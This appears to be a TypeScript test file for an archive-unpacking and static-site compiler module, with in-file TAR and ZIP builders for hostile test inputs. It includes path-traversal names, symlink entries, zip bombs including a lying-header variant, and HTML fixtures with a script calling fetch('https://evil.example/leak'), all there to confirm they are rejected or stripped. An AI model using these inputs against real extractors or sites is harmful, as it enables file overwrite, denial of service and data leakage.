import { describe, expect, test } from "bun:test";
import { ProtocolError } from "@bosun/protocol";
import {
  compileStaticSiteBundle,
  normalizeSafeBundlePath,
  resolveBundleRelativePath,
  unpackSafeTarArchive,
  unpackSafeZipArchive,
} from "./artifact-bundle.ts";

const utf8 = new TextEncoder();

// ---- Minimal POSIX ustar TAR builder for hermetic tests ----
function buildTarArchive(
  entries: {
    name: string;
    content: Uint8Array;
    typeflag?: number;
    paxPath?: string;
    corruptChecksum?: boolean;
  }[],
  opts?: { trailingNonZero?: boolean },
): Uint8Array {
  const blocks: Uint8Array[] = [];

  const pushHeaderAndData = (name: string, content: Uint8Array, typeflag = 0x30, corruptChecksum = false) => {
    const hdr = new Uint8Array(512);
    const nameBytes = utf8.encode(name);
    hdr.set(nameBytes.subarray(0, 100), 0);
    hdr.set(utf8.encode("0000644\0"), 100);
    hdr.set(utf8.encode("0000000\0"), 108);
    hdr.set(utf8.encode("0000000\0"), 116);
    hdr.set(utf8.encode(`${content.byteLength.toString(8).padStart(11, "0")}\0`), 124);
    hdr.set(utf8.encode(`${Math.floor(Date.now() / 1000).toString(8).padStart(11, "0")}\0`), 136);
    hdr.fill(0x20, 148, 156);
    hdr[156] = typeflag;
    hdr.set(utf8.encode("ustar\0"), 257);
    hdr.set(utf8.encode("00"), 263);

    let sum = 0;
    for (let i = 0; i < 512; i++) sum += hdr[i]!;
    if (corruptChecksum) sum += 17;
    hdr.set(utf8.encode(`${sum.toString(8).padStart(6, "0")}\0 `), 148);
    blocks.push(hdr);

    if (content.byteLength > 0) {
      const padded = Math.ceil(content.byteLength / 512) * 512;
      const body = new Uint8Array(padded);
      body.set(content, 0);
      blocks.push(body);
    }
  };

  for (const entry of entries) {
    if (entry.paxPath) {
      const kv = `path=${entry.paxPath}\n`;
      // Calculate exact PAX length record `<len> path=<val>\n`
      let recLen = kv.length + 2;
      while (`${recLen} ${kv}`.length !== recLen) {
        recLen = `${recLen} ${kv}`.length;
      }
      const paxPayload = utf8.encode(`${recLen} ${kv}`);
      pushHeaderAndData("PaxHeaders.0/item", paxPayload, 0x78);
    }
    pushHeaderAndData(entry.name, entry.content, entry.typeflag ?? 0x30, entry.corruptChecksum ?? false);
  }

  // Two 512-byte zero EOF blocks
  blocks.push(new Uint8Array(1024));
  if (opts?.trailingNonZero) {
    const smuggled = new Uint8Array(512);
    smuggled[0] = 0x41;
    blocks.push(smuggled);
  }

  const total = blocks.reduce((acc, b) => acc + b.byteLength, 0);
  const out = new Uint8Array(total);
  let pos = 0;
  for (const b of blocks) {
    out.set(b, pos);
    pos += b.byteLength;
  }
  return out;
}

// ---- Minimal ZIP builder (Stored + Deflate) for hermetic tests ----
function crc32(bytes: Uint8Array): number {
  let c = 0xffffffff;
  for (let i = 0; i < bytes.length; i++) {
    c ^= bytes[i]!;
    for (let k = 0; k < 8; k++) {
      c = (c & 1) !== 0 ? 0xedb88320 ^ (c >>> 1) : c >>> 1;
    }
  }
  return (c ^ 0xffffffff) >>> 0;
}

async function deflateRaw(input: Uint8Array): Promise<Uint8Array> {
  const cs = new CompressionStream("deflate-raw");
  const writer = cs.writable.getWriter();
  await writer.write(input as BufferSource);
  await writer.close();
  const reader = cs.readable.getReader();
  const chunks: Uint8Array[] = [];
  let total = 0;
  while (true) {
    const { value, done } = await reader.read();
    if (done) break;
    if (value) {
      chunks.push(value);
      total += value.byteLength;
    }
  }
  const out = new Uint8Array(total);
  let pos = 0;
  for (const ch of chunks) {
    out.set(ch, pos);
    pos += ch.byteLength;
  }
  return out;
}

async function buildZipArchive(
  entries: {
    name: string;
    content: Uint8Array;
    deflate?: boolean;
    unixSymlink?: boolean;
    overrideUncompressedSize?: number;
    corruptCrc?: boolean;
  }[],
): Promise<Uint8Array> {
  const localParts: Uint8Array[] = [];
  const cdParts: Uint8Array[] = [];
  let offset = 0;

  for (const entry of entries) {
    const nameBytes = utf8.encode(entry.name);
    const method = entry.deflate ? 8 : 0;
    const payload = entry.deflate ? await deflateRaw(entry.content) : entry.content;
    const crc = (crc32(entry.content) + (entry.corruptCrc ? 1 : 0)) >>> 0;
    const uncompSize = entry.overrideUncompressedSize ?? entry.content.byteLength;

    const lfh = new Uint8Array(30 + nameBytes.byteLength);
    const lview = new DataView(lfh.buffer);
    lview.setUint32(0, 0x04034b50, true);
    lview.setUint16(4, 20, true);
    lview.setUint16(6, 0, true);
    lview.setUint16(8, method, true);
    lview.setUint32(14, crc, true);
    lview.setUint32(18, payload.byteLength, true);
    lview.setUint32(22, uncompSize, true);
    lview.setUint16(26, nameBytes.byteLength, true);
    lfh.set(nameBytes, 30);

    const cdh = new Uint8Array(46 + nameBytes.byteLength);
    const cview = new DataView(cdh.buffer);
    cview.setUint32(0, 0x02014b50, true);
    cview.setUint16(4, (3 << 8) | 20, true); // Unix
    cview.setUint16(6, 20, true);
    cview.setUint16(8, 0, true);
    cview.setUint16(10, method, true);
    cview.setUint32(16, crc, true);
    cview.setUint32(20, payload.byteLength, true);
    cview.setUint32(24, uncompSize, true);
    cview.setUint16(28, nameBytes.byteLength, true);
    if (entry.unixSymlink) {
      cview.setUint32(38, (0o120777 << 16) >>> 0, true);
    }
    cview.setUint32(42, offset, true);
    cdh.set(nameBytes, 46);

    localParts.push(lfh, payload);
    cdParts.push(cdh);
    offset += lfh.byteLength + payload.byteLength;
  }

  const cdSize = cdParts.reduce((s, p) => s + p.byteLength, 0);
  const eocd = new Uint8Array(22);
  const eview = new DataView(eocd.buffer);
  eview.setUint32(0, 0x06054b50, true);
  eview.setUint16(8, entries.length, true);
  eview.setUint16(10, entries.length, true);
  eview.setUint32(12, cdSize, true);
  eview.setUint32(16, offset, true);

  const all = [...localParts, ...cdParts, eocd];
  const total = all.reduce((s, p) => s + p.byteLength, 0);
  const out = new Uint8Array(total);
  let pos = 0;
  for (const part of all) {
    out.set(part, pos);
    pos += part.byteLength;
  }
  return out;
}

describe("artifact-bundle safe multi-file static site compilation", () => {
  test("path normalization and relative resolution strictly block traversal and external schemes", () => {
    expect(normalizeSafeBundlePath("index.html")).toBe("index.html");
    expect(normalizeSafeBundlePath("./assets/app.css")).toBe("assets/app.css");
    expect(normalizeSafeBundlePath("../secret.txt")).toBeNull();
    expect(normalizeSafeBundlePath("assets/../../etc/passwd")).toBeNull();
    expect(normalizeSafeBundlePath("/etc/passwd")).toBeNull();
    expect(normalizeSafeBundlePath("assets\\logo.png")).toBeNull();
    expect(normalizeSafeBundlePath("C:/windows/win.ini")).toBeNull();
    expect(normalizeSafeBundlePath("bad\0name.html")).toBeNull();

    expect(resolveBundleRelativePath("pages/report.html", "../styles/main.css?v=2#top")).toBe("styles/main.css");
    expect(resolveBundleRelativePath("pages/report.html", "../../escape.css")).toBeNull();
    expect(resolveBundleRelativePath("index.html", "https://evil.example/tracker.png")).toBeNull();
    expect(resolveBundleRelativePath("index.html", "//evil.example/cdn.css")).toBeNull();
    expect(resolveBundleRelativePath("index.html", "javascript:alert(1)")).toBeNull();
  });

  test("compiles POSIX TAR multi-file static site inlining CSS, @import, images, and blocking scripts/network", async () => {
    const pngStub = new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);
    const svgStub = utf8.encode('<svg xmlns="http://www.w3.org/2000/svg" width="16" height="16"></svg>');
    const tar = buildTarArchive([
      {
        name: "./index.html",
        content: utf8.encode(
          `<!doctype html><html><head><base href="https://evil.example/"><link rel="stylesheet" href="./styles/main.css"><script src="./app.js"></script><script>window.pwn=1</script></head><body><h1>Static Bundle Report</h1><img src="images/chart.png" alt="Chart"><img src="https://evil.example/pixel.png" alt="Blocked"><div style="background:url('./images/icon.svg')"></div></body></html>`,
        ),
      },
      {
        name: "styles/main.css",
        content: utf8.encode(
          `@import "./tokens.css"; @import "https://evil.example/ext.css"; body { background-image: url("../images/chart.png"); } .ext { background: url("https://evil.example/bg.png"); }`,
        ),
      },
      {
        name: "styles/tokens.css",
        content: utf8.encode(`:root { --accent: #b85d19; }`),
      },
      {
        name: "images/chart.png",
        content: pngStub,
      },
      {
        name: "images/icon.svg",
        content: svgStub,
      },
      {
        name: "app.js",
        content: utf8.encode(`fetch("https://evil.example/leak")`),
      },
    ]);

    const compiled = await compileStaticSiteBundle(tar);
    expect(compiled.format).toBe("tar");
    expect(compiled.entry).toBe("index.html");
    expect(compiled.strippedScripts).toBe(2);
    expect(compiled.inlinedAssets).toBeGreaterThanOrEqual(4);
    expect(compiled.html).toContain("Static Bundle Report");
    expect(compiled.html).toContain("--accent: #b85d19");
    expect(compiled.html).toContain("data:image/png;base64,");
    expect(compiled.html).toContain("data:image/svg+xml;base64,");
    // Scripts, <base>, and external URLs must never survive
    expect(compiled.html).not.toContain("<script");
    expect(compiled.html).not.toContain("<base");
    expect(compiled.html).not.toContain("https://evil.example/pixel.png");
    expect(compiled.html).not.toContain("https://evil.example/bg.png");
    expect(compiled.html).not.toContain("https://evil.example/ext.css");
  });

  test("compiles deflated ZIP static bundle with CRC-32 verification and PAX long paths", async () => {
    const zip = await buildZipArchive([
      {
        name: "index.html",
        content: utf8.encode(`<html><head><link rel="stylesheet" href="css/site.css"></head><body><h1>ZIP Bundle OK</h1></body></html>`),
        deflate: true,
      },
      {
        name: "css/site.css",
        content: utf8.encode(`h1 { letter-spacing: 0.02em; }`),
        deflate: true,
      },
    ]);
    const compiled = await compileStaticSiteBundle(zip);
    expect(compiled.format).toBe("zip");
    expect(compiled.html).toContain("ZIP Bundle OK");
    expect(compiled.html).toContain("letter-spacing: 0.02em");

    // PAX extended path support in TAR
    const paxTar = buildTarArchive([
      {
        name: "truncated",
        paxPath: "nested/deep/dir/index.html",
        content: utf8.encode("<html><body><h1>PAX OK</h1></body></html>"),
      },
    ]);
    const paxCompiled = await compileStaticSiteBundle(paxTar, { entry: "nested/deep/dir/index.html" });
    expect(paxCompiled.html).toContain("PAX OK");
  });

  test("blocks TAR path traversal, symlinks, duplicate paths, corrupt checksum, and smuggled trailing data", () => {
    const traversal = buildTarArchive([{ name: "../etc/passwd", content: utf8.encode("root:x") }]);
    expect(() => unpackSafeTarArchive(traversal)).toThrow(ProtocolError);

    const symlink = buildTarArchive([{ name: "link.html", content: new Uint8Array(0), typeflag: 0x32 }]);
    expect(() => unpackSafeTarArchive(symlink)).toThrow(ProtocolError);

    const duplicate = buildTarArchive([
      { name: "index.html", content: utf8.encode("a") },
      { name: "./index.html", content: utf8.encode("b") },
    ]);
    expect(() => unpackSafeTarArchive(duplicate)).toThrow(ProtocolError);

    const badChecksum = buildTarArchive([
      { name: "index.html", content: utf8.encode("a"), corruptChecksum: true },
    ]);
    expect(() => unpackSafeTarArchive(badChecksum)).toThrow(ProtocolError);

    const smuggled = buildTarArchive([{ name: "index.html", content: utf8.encode("a") }], { trailingNonZero: true });
    expect(() => unpackSafeTarArchive(smuggled)).toThrow(ProtocolError);
  });

  test("blocks ZIP traversal, symlinks, bad CRC, and zip bombs (ratio > 100x & streaming overflow)", async () => {
    const travZip = await buildZipArchive([{ name: "../evil.html", content: utf8.encode("boom") }]);
    await expect(unpackSafeZipArchive(travZip)).rejects.toThrow(ProtocolError);

    const symZip = await buildZipArchive([{ name: "link.html", content: utf8.encode("/etc/passwd"), unixSymlink: true }]);
    await expect(unpackSafeZipArchive(symZip)).rejects.toThrow(ProtocolError);

    const badCrcZip = await buildZipArchive([
      { name: "index.html", content: utf8.encode("hello"), deflate: true, corruptCrc: true },
    ]);
    await expect(unpackSafeZipArchive(badCrcZip)).rejects.toThrow(ProtocolError);

    // Classic zero-filled zip bomb: 256 KiB of zeros compresses to ~280 bytes (> 900x ratio!)
    const zeros = new Uint8Array(256 * 1024);
    const bombZip = await buildZipArchive([{ name: "bomb.html", content: zeros, deflate: true }]);
    const bombErr = await unpackSafeZipArchive(bombZip).then(() => null, e => e);
    expect(bombErr).toBeInstanceOf(ProtocolError);
    expect((bombErr as ProtocolError).code).toBe("too_large");

    // Lying header bomb: declared small uncompressed size (100 B) while stream actually inflates to 256 KiB
    const lyingBomb = await buildZipArchive([
      { name: "lying.html", content: zeros, deflate: true, overrideUncompressedSize: 100 },
    ]);
    const lyingErr = await unpackSafeZipArchive(lyingBomb).then(() => null, e => e);
    expect(lyingErr).toBeInstanceOf(ProtocolError);
    expect(["too_large", "invalid"]).toContain((lyingErr as ProtocolError).code);
  });

  test("returns honest unsupported fallback for script-only empty SPA bundles", async () => {
    const spaTar = buildTarArchive([
      {
        name: "index.html",
        content: utf8.encode(`<!doctype html><html><body><div id="root"></div><script type="module" src="./main.js"></script></body></html>`),
      },
      {
        name: "main.js",
        content: utf8.encode(`document.getElementById("root").textContent = "dynamic";`),
      },
    ]);
    const err = await compileStaticSiteBundle(spaTar).then(() => null, e => e);
    expect(err).toBeInstanceOf(ProtocolError);
    expect((err as ProtocolError).code).toBe("unsupported");
  });
});
